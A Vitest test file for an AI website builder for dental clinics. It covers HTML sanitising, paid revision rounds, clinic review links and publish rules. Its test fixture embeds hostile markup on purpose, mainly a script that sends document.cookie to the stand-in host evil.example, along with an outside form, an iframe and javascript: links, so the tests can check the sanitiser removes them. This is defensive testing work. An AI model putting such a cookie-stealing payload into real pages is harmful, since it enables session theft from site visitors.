// Build with AI (Ops custom websites): cleaning, rounds, clinic review, publishing.
import { describe, it, expect, afterEach } from "vitest";
import { freshStore, approvedClinic, publishable } from "./helpers";
import { store } from "@/lib/store";
import { resolveSite } from "@/lib/resolve";
import * as custom from "@/lib/custom-sites";

freshStore();
afterEach(() => custom.setBuilder(null));

const PAGE = (extra = "") => `<style>.rc h1{color:#1F3B36} .rc .hero{background:url(https://evil.example/x.png)} @import url(https://evil.example/a.css);</style>
<div class="rc"><header><h1>Gentle dental care in HSR Layout</h1><nav><a href="#book" onclick="steal()">Book</a> <a href="javascript:alert(1)">x</a></nav></header>
<section id="about"><p>${"We look after families with calm, careful dentistry. ".repeat(6)}${extra}</p><img src="https://evil.example/stock.jpg" alt="stock"></section>
<script>fetch("https://evil.example?c="+document.cookie)</script><iframe src="https://evil.example"></iframe><form action="https://evil.example"><input name="p"></form>
<section id="book"><h2>Book a visit</h2><div data-radana-booking></div></section></div>`;

describe("cleaning the AI's HTML", () => {
  it("keeps layout, text and scoped CSS; drops scripts, frames, forms, handlers, outside images and imports; keeps one booking spot", () => {
    const html = custom.cleanHtml(PAGE() + '<div data-radana-booking=""></div>', ["https://blob.example/hero.jpg"]);
    expect(html).toMatch(/<h1>Gentle dental care in HSR Layout<\/h1>/);
    expect(html).toMatch(/\.rc h1\{color:#1F3B36\}/);
    for (const bad of [/<script/i, /<iframe/i, /<form/i, /<input/i, /onclick/i, /javascript:/i, /@import/i, /evil\.example/i]) expect(html).not.toMatch(bad);
    expect(html.split(custom.BOOKING_MARK).length).toBe(2);
  });
  it("adds a booking spot if the design forgot one", () => {
    expect(custom.cleanHtml('<div class="rc"><p>hi</p></div>', [])).toContain(custom.BOOKING_MARK);
  });
});

describe("Build with AI", () => {
  it("first design is free, then 3 rounds; a 4th needs an extra paid round", async () => {
    const { tenant } = await approvedClinic("Custom Dental");
    let prompts: string[] = [];
    custom.setBuilder(async (_s, p) => { prompts.push(p); return PAGE(); });
    await custom.startCustomSite(tenant.id, "Calm, green and gold, big photos");
    await expect(custom.startCustomSite(tenant.id, "again")).rejects.toThrow(/already has/);
    expect((await custom.buildVersion(tenant.id, "")).version).toBe(1);
    expect(prompts[0]).toMatch(/Calm, green and gold/);
    expect(prompts[0]).toMatch(/Clinic: Custom Dental/);
    await expect(custom.buildVersion(tenant.id, "")).rejects.toThrow(/Say what to change/);
    for (const n of [2, 3, 4]) expect((await custom.buildVersion(tenant.id, `change ${n}`)).version).toBe(n);
    expect(prompts[3]).toMatch(/Current version \(v3\)/);
    await expect(custom.buildVersion(tenant.id, "one more")).rejects.toThrow(/included rounds are used/);
    const r = await custom.buildVersion(tenant.id, "one more", { extraRound: true });
    expect([r.version, r.project.roundsUsed, r.project.extraRounds]).toEqual([5, 4, 1]);
    prompts = [];
  });

  it("the clinic reviews by private link, and only clean wording can go live", async () => {
    const { tenant } = await approvedClinic("Review Dental");
    await publishable(tenant);
    custom.setBuilder(async () => PAGE("We are the best clinic in Bengaluru."));
    await custom.startCustomSite(tenant.id, "brief");
    const v1 = await custom.buildVersion(tenant.id, "");
    expect(v1.warnings).toContain("best");
    const url = await custom.reviewLink(tenant.id);
    const token = url.split("/custom-review/")[1];
    await custom.clinicReply(token, { text: "Remove the word best please" });
    expect((await store.clinic.getCustomSite(tenant.id))!.messages.some((m) => m.who === "clinic" && /Remove the word best/.test(m.text))).toBe(true);
    await expect(custom.publishCustom(tenant.id, 1)).rejects.toThrow(/best isn't allowed/);
    custom.setBuilder(async () => PAGE());
    await custom.buildVersion(tenant.id, "Remove the word best");
    await custom.clinicReply(token, { approve: true });
    expect((await store.clinic.getCustomSite(tenant.id))!.status).toBe("approved");
    await custom.publishCustom(tenant.id, 2);
    const live = await resolveSite(tenant.domain.subdomain || (await store.getTenant(tenant.id))!.domain.subdomain);
    expect(live?.customHtml).toContain("Gentle dental care");
    await custom.unpublishCustom(tenant.id);
    expect((await resolveSite((await store.getTenant(tenant.id))!.domain.subdomain))?.customHtml).toBeNull();
    // A new review link stops the old one.
    await custom.reviewLink(tenant.id);
    await expect(custom.clinicReply(token, { approve: true })).rejects.toThrow(/isn't valid/);
  });

  it("can't publish before the clinic's standard site is live", async () => {
    const { tenant } = await approvedClinic("Early Dental");
    custom.setBuilder(async () => PAGE());
    await custom.startCustomSite(tenant.id, "brief");
    await custom.buildVersion(tenant.id, "");
    await expect(custom.publishCustom(tenant.id, 1)).rejects.toThrow(/standard site first/);
  });
});
